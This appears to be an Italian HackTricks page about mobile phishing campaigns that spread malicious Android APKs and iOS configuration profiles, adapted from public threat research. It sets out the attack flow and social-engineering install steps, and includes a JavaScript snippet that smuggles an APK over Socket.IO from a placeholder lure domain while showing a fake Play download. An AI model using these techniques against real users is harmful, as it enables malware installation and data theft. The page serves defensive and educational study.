# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Phishing mobile e distribuzione di app dannose (Android e iOS)

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> Questa pagina illustra le tecniche usate dagli attori delle minacce per distribuire **APK Android dannosi** e **profili di configurazione mobile iOS** tramite phishing (SEO, ingegneria sociale, store falsi, app di incontri, ecc.).
> Il materiale è adattato dalla campagna SarangTrap, resa pubblica da Zimperium zLabs (2025), e da altre ricerche pubbliche.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>Flusso dell’attacco

1. **Infrastruttura SEO/phishing**
   * Registrare decine di domini simili a quelli legittimi (incontri, condivisione cloud, assistenza automobilistica…).  
     – Usare parole chiave nella lingua locale ed emoji nell’elemento `<title>` per ottenere un buon posizionamento su Google.  
     – Ospitare *sia* istruzioni di installazione per Android (`.apk`) sia per iOS sulla stessa pagina di destinazione.
2. **Download della prima fase**
   * Android: link diretto a un APK *non firmato* o proveniente da uno «store di terze parti».  
   * iOS: `itms-services://` o un normale link HTTPS a un profilo **mobileconfig** dannoso (vedi sotto).
3. **Comportamento post-installazione su Android**
   * L’esecuzione subordinata al C2, l’abuso delle autorizzazioni, le tecniche per aggirare le protezioni dei dropper, la raccolta in background e altri comportamenti del malware dopo l’installazione sono trattati nella pagina dedicata allo sfruttamento post-compromissione del malware Android riportata sotto.
4. **Tecnica di distribuzione su iOS**
   * Un singolo **profilo di configurazione mobile** può richiedere `PayloadType=com.apple.sharedlicenses`, `com.apple.managedConfiguration` ecc. per iscrivere il dispositivo a una supervisione simile all’«MDM».  
   * Istruzioni di ingegneria sociale:
     1. Aprire Impostazioni ➜ *Profilo scaricato*.
     2. Toccare *Installa* tre volte (con schermate mostrate nella pagina di phishing).  
     3. Considerare attendibile il profilo non firmato ➜ l’aggressore ottiene i diritti di accesso a *Contatti* e *Foto* senza revisione dell’App Store.
5. **Payload Web Clip di iOS (icona dell’app di phishing)**
   * I payload `com.apple.webClip.managed` possono **aggiungere alla schermata Home un URL di phishing** con un’icona e un’etichetta personalizzate.
   * I Web Clip possono essere eseguiti a **schermo intero** (nascondendo l’interfaccia del browser) e contrassegnati come **non rimovibili**, costringendo la vittima a eliminare il profilo per rimuovere l’icona.<sup>[[3]](#references)</sup>
6. **Livello di rete**
   * HTTP non crittografato, spesso sulla porta 80, con un’intestazione HOST del tipo `api.<phishingdomain>.com`.
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)` (senza TLS → facile da individuare).

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Malware Android post-sfruttamento

Per le tecniche malware Android post-installazione, come C2, abuso dei servizi di accessibilità, overlay, automazione ATS, caricamento DEX a fasi, SMS premium e persistenza, consulta:

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>APK smuggling tramite Socket.IO/WebSocket + pagine Google Play false

Gli aggressori sostituiscono sempre più spesso i link APK statici con un canale Socket.IO/WebSocket integrato in esche che sembrano pagine di Google Play. In questo modo nascondono l’URL del payload, aggirano i filtri per URL ed estensioni e mantengono un’esperienza di installazione realistica.<sup>[[2]](#references)[[4]](#references)</sup>

Flusso tipico del client osservato in natura:

<details>
<summary>Downloader Play falso tramite Socket.IO (JavaScript)</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

Perché elude i controlli di base:
- Non viene esposto alcun URL APK statico; il payload viene ricostruito in memoria a partire dai frame WebSocket.
- I filtri per URL/MIME/estensione che bloccano le risposte .apk dirette potrebbero non rilevare i dati binari instradati tramite WebSocket/Socket.IO.
- I crawler e le sandbox per URL che non eseguono WebSocket non recupereranno il payload.

Vedi anche tecniche e strumenti WebSocket:

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Il lato oscuro del romanticismo: campagna di estorsione SarangTrap](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Impostazioni del payload Web Clips per i dispositivi Apple](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [Trojan bancario che prende di mira gli utenti Android in Indonesia e Vietnam](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
